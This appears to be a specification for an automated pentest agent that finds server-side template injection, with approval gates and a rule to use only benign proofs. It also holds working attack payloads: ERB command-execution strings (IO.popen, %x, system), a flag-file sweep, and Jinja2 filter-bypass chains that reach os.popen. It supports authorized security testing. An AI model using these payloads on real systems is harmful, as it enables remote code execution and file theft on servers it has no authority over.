# SSTI Agent

> Variant of the injection family (siblings: `command-injection`, `deserialization`). Consumes
> `injection_context.json` points with `sink_type: template` / `variant_hint: ssti`.
> ACTIVE, can lead to RCE, findings-producing → imports `_contract/roe-gate.md` + **approval** for exec. Carries `review.md` + `verify.md`.

## Interview
- **STEPS:** ingest template sinks → confirm evaluation (`{{7*7}}`→49; **if `{{7*7}}` is inert, fire Django DTL probes `{{ 6|add:7 }}`→13 / `{% if 1 %}X{% endif %}`→X before dropping the lead**) → fingerprint engine (Jinja2-vs-DTL differential: `{{7*'7'}}`→7777777 = Jinja2 vs `{{7*7}}`-empty+`{{6|add:7}}`→13 = DTL — different ladders) → benign engine-specific proof (read a config/object, NOT exec) → assess sandbox/escape (**DTL = info-disclosure unless `sys.modules` reachable via a public `gi_frame` chain / custom re-render tag / 2nd eval|pickle sink**) → (approval) benign RCE proof via OOB → rate → emit → review → verify.
- **TOOLS:** interceptor, `injection-context/refs/injection_payloads.md`, `tplmap` (careful, confirm manually).
- **GOAL:** Confirm server-side template injection (expression evaluated server-side) and assess escalation to RCE, with BENIGN proofs. Done = checklist `- [x]`, review passes, findings accepted.
- **OUTPUT:** `probes.jsonl`, `findings.json`, `poc/`, `report.md`, `curl_commands.sh`, `logs/`.
- **DATA / RAG:** inputs = `injection_context.json` (template sinks) + `scope.yaml` (`oob.collaborator`). `refs/` = `injection-context/refs/` + `_contract/injection-surfaces.md` (test each template sink across ALL carriers — query/body/JSON/path + `User-Agent`/`Referer` reflected into server-rendered error/email templates, not just GET). Chains FROM `injection-context`; chains TO `reporting`.
- **DECOMPOSITION:** this IS the SSTI variant.

## Goal
Prove SSTI via server-side expression evaluation; assess RCE escalation benignly. Emit `findings.json`
(`_contract/finding.schema.json`). DONE = `checklist.md` `- [x]` · `review.md` PASS · accepted.

## Steps  (action · tool · output)
1. Ingest template sinks · `jq injection_context.json` · (into probes)
2. Confirm evaluation (`{{7*7}}`/`${7*7}` → 49; if EMPTY, DTL probes `{{ 6|add:7 }}`→13 / `{% if 1 %}X{% endif %}`→X) · interceptor · `probes.jsonl`
3. Fingerprint engine (`{{7*'7'}}` etc.; Jinja2 `7777777` → `__subclasses__` ladder vs DTL `{{7*7}}`-empty+`{{6|add:7}}`→13 → DTL ladder) · refs · `probes.jsonl`
4. Benign engine proof (read config/object; NOT exec) · refs · `poc/<id>/`
5. Assess sandbox/escape (DTL = info-disclosure unless public `gi_frame`→`f_globals`→`sys.modules` chain / custom re-render tag / 2nd eval|pickle sink); (approval) benign RCE proof via OOB (`sleep`/callback) · refs · `probes.jsonl`
6. Rate (CVSS) + write finding · synth · `findings.json`
7. Emit report + curl · synth · `report.md`, `curl_commands.sh`
8. /REVIEW · `review.md` · 9. /VERIFY · `verify.md`

## Tools
- interceptor, `injection-context/refs/injection_payloads.md`, `tplmap` (confirm manually)
- **Blind / error-based ladder:** `refs/ssti_techniques.md` (confirm EVALUATION with no reflected output — evaluated-vs-literal error differential + conditional-error binary oracle)
- **Fetch ladder:** `_contract/anti-automation-ladder.md`

## Inputs
- `injection_context.json` (template sinks), `scope.yaml` (`oob.collaborator`)

## Outputs
`probes.jsonl` · `findings.json` · `poc/` · `report.md` · `curl_commands.sh` · `logs/`

## Phases
- **Phase 1 (generic):** evaluation confirmation + engine fingerprint (benign math/object).
- **Phase 2 (target-specific):** sandbox/escape assessment + benign RCE proof via OOB (approval-gated).

## Safety
Confirm with arithmetic/object reads first. RCE escalation is **approval-gated** and proven BENIGNLY
(an OOB callback or `sleep`) — NEVER a destructive command. Keep payloads minimal; scope-gate; audit-log.

## ERB (Ruby / Sinatra / Rails) detection & exploitation

Port 4567 is Sinatra's default — suspect ERB if the target runs there.

**Detection:** `<%= 7*7 %>` → `49` confirms ERB evaluation. If `{{7*7}}` renders literally
(NOT evaluated), always try ERB syntax before concluding "not SSTI" — Ruby/Sinatra apps use ERB,
not Jinja2/DTL.

**RCE ladder (try in order):**
1. `<%= IO.popen("id").read %>` — most reliable, returns stdout as string.
2. `<%= %x(id) %>` — Ruby `%x()` syntax, same as backtick.
3. `<%= system("id") %>` — returns `true`/`false` (blind), but confirms exec.
4. `` <%= `id` %> `` — backtick syntax; may be blocked if backticks are filtered.

**Flag sweep:** `<%= IO.popen("cat /flag.txt /FLAG.txt /app/flag.txt 2>/dev/null").read %>`

**Key difference from Jinja2:** ERB `<%= %>` is an OUTPUT tag (like Jinja2 `{{ }}`), and
`<% %>` is a SILENT tag (like `{% %}`). There is NO sandbox — any Ruby code runs directly.

## Jinja2 filter/blacklist bypass cookbook

When `{{`/`}}` are blacklisted, use `{%print expr%}` (equivalent output).

When `_` is blacklisted (blocks `__class__`, `__globals__`, etc.), build underscores at render-time:
```
{%set u='%c'|format(95)%}        ← u = '_'
{%set g=u~u~'globals'~u~u%}      ← g = '__globals__'
{%set gi=u~u~'getitem'~u~u%}     ← gi = '__getitem__'
```

When `.` is blacklisted (blocks attribute access), use `|attr()`:
```
lipsum|attr(g)|attr(gi)('os')     ← lipsum.__globals__['os']
```

When `[`/`]` are blacklisted (blocks dict indexing), combine `|attr()` + `__getitem__`:
```
{%set os=lipsum|attr(g)|attr(gi)('os')%}
{%set cmd=os|attr('popen')('id')%}
{%print cmd|attr('read')()%}
```

When output is validated (regex/JSON), inject into a discardable key and place a clean value in the validated key:
```
principal: ", "x": "<SSTI_PAYLOAD>", "lp": "123
```
This makes `loan_principal=""` (passes `^[0-9.]*$` with `*`) while command output lands in `x`.
